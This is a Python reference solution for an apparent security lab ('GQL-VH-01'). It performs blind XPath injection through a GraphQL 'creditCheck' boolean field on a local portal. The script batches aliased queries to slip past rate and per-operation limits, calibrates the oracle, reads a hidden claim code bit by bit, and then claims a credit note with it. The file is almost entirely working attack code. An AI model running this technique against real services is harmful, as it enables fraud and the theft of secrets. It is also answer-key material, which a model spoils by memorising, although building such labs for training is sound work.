#!/usr/bin/env python3
"""GQL-VH-01 · Credit check: one bit, three requests a minute. Reference solution.

Reads the per-reset claim code of credit note CN-2026-0417 through the Partner API's creditCheck, which answers only
true or false, three requests a minute and ten checks per operation, by sending ten operations in one batch: one
request maps the record and calibrates, one more reads every bit of the code. Then claims the credit note with it.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import string
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

USER = "jordan.reyes"
NOTE = "CN-2026-0417"
PER_OPERATION = 10          # the gateway's limit of creditCheck uses in one operation
BATCH = 10                  # operations in one request (Developers > GraphQL > Variables and batching)
FALSE_LEFT = "9999999*not({})"   # more than any credit limit unless the condition is true; needs no spaces


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "GQL-VH-01", **fields}))
    sys.exit(0 if ok else 1)


class Portal:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.token = None
        self.requests = 0

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username, password):
        _, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": username, "password": password,
                                       "csrf_token": csrf.group(1) if csrf else ""}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def gql(self, body):
        """POST /partners/graphql with one operation (a dict) or a batch (a list); the parsed JSON."""
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        status, text = self.http("/partners/graphql", json.dumps(body).encode(), headers)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/partners/graphql answered HTTP {status} without JSON")


def ask(portal, conditions):
    """Each XPath condition's truth, through creditCheck: ten aliases per operation, ten operations per request.
    Waits out the gateway's per-minute limit when it is reached. None for an alias whose operation failed."""
    answers = []
    for start in range(0, len(conditions), PER_OPERATION * BATCH):
        chunk = conditions[start:start + PER_OPERATION * BATCH]
        ops = []
        for o in range(0, len(chunk), PER_OPERATION):
            aliases = " ".join(f'c{i}: creditCheck(amount: "{FALSE_LEFT.format(cond)}")'
                               for i, cond in enumerate(chunk[o:o + PER_OPERATION]))
            ops.append({"query": "{ " + aliases + " }"})
        for attempt in range(3):
            results = portal.gql(ops)
            codes = {e.get("extensions", {}).get("code") for r in results for e in r.get("errors") or []}
            if "RATE_LIMITED" not in codes:
                break
            log("creditCheck: 3 requests a minute reached; waiting 61 seconds")
            time.sleep(61)
        for o, result in enumerate(results):
            n = min(PER_OPERATION, len(chunk) - o * PER_OPERATION)
            data = result.get("data") or {}
            answers += [data.get(f"c{i}") if data else None for i in range(n)]
    return answers


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    p = Portal(args.url)

    # 1. The sandbox partner's e-mail address and API PIN are on Developers > GraphQL > Partner API.
    p.sign_in(USER, args.password)
    _, docs = p.http("/developers/graphql")
    found = re.search(r'partnerLogin\(email: \\"([^\\"]+)\\", pin: \\"(\d+)\\"\)', html.unescape(docs))
    if not found:
        finish(False, reason="no partner sign-in sample on /developers/graphql")
    email, pin = found.groups()
    login = p.gql({"query": "mutation($e: String!, $p: String!) { partnerLogin(email: $e, pin: $p) { token } }",
                   "variables": {"e": email, "p": pin}})
    p.token = ((login.get("data") or {}).get("partnerLogin") or {}).get("token")
    if not p.token:
        finish(False, reason=f"partnerLogin failed for {email}")
    log(f"signed in to the Partner API as {email}")

    # 2. The credit notes, in document order: the approved one is the target.
    notes = (p.gql({"query": "{ creditNotes { id status } }"}).get("data") or {}).get("creditNotes") or []
    position = next((i + 1 for i, n in enumerate(notes) if n["id"] == NOTE), None)
    if position is None:
        finish(False, reason=f"{NOTE} is not among the account's credit notes")
    log(f"credit notes: {[(n['id'], n['status']) for n in notes]}; {NOTE} is number {position}")

    # 3. The claim code's format, from fileClaim's validation message (a malformed code costs no attempt).
    refused = p.gql({"query": f'mutation {{ fileClaim(creditNote: "{NOTE}", claimCode: "?") {{ id }} }}'})
    message = (refused.get("errors") or [{}])[0].get("message", "")
    length = int(re.search(r"(\d+) characters", message).group(1))
    excluded = set(re.search(r"without ([^.]+)", message).group(1).replace(" or ", ", ").split(", "))
    alphabet = "".join(ch for ch in string.ascii_uppercase + string.digits if ch not in excluded)
    log(f"claim codes: {length} characters of {alphabet}")

    # 4. One request: calibrate the oracle and check the map. The amount sits after `>=` in a numeric comparison,
    #    spaces are stripped, so a condition is wrapped as 9999999*not(condition): true when the condition holds.
    code = f"credit-notes/note[{position}]/@claim-code"
    checks = ["1=1", "1=2", "name(*[5])='credit-notes'", f"credit-notes/note[{position}]/@id='{NOTE}'",
              f"string-length({code})={length}"]
    calibration = ask(p, checks)
    log(f"calibration and map: {dict(zip(checks, calibration))}")
    if calibration[:2] != [True, False]:
        finish(False, reason="creditCheck does not evaluate the amount as XPath (no oracle): the injection is blocked",
               requests=p.requests)
    if not all(calibration[2:]):
        finish(False, reason="the credit note's claim code is not where the map says", requests=p.requests)

    # 5. One more request: every bit of every character, five questions a character, 100 questions a request.
    bits = len(alphabet).bit_length() - 1
    sets = ["".join(ch for k, ch in enumerate(alphabet) if k >> b & 1) for b in range(bits)]
    questions = [f"contains('{s}',substring({code},{i},1))" for i in range(1, length + 1) for s in sets]
    answers = ask(p, questions)
    if None in answers:
        finish(False, reason="some checks failed", requests=p.requests)
    claim = "".join(alphabet[sum(answers[(i * bits) + b] << b for b in range(bits))] for i in range(length))
    log(f"claim code: {claim}")

    # 6. Claim the credit note with it.
    result = p.gql({"query": "mutation($n: ID!, $c: String!) { fileClaim(creditNote: $n, claimCode: $c) "
                             "{ id amount currency status appliedTo } }", "variables": {"n": NOTE, "c": claim}})
    claimed = (result.get("data") or {}).get("fileClaim")
    if not claimed or claimed.get("status") != "CLAIMED":
        finish(False, reason="fileClaim refused the code: " + json.dumps(result.get("errors")), claim_code=claim,
               requests=p.requests)
    finish(True, credit_note=NOTE, claim_code=claim, amount=claimed["amount"], currency=claimed["currency"],
           requests=p.requests)


if __name__ == "__main__":
    main()
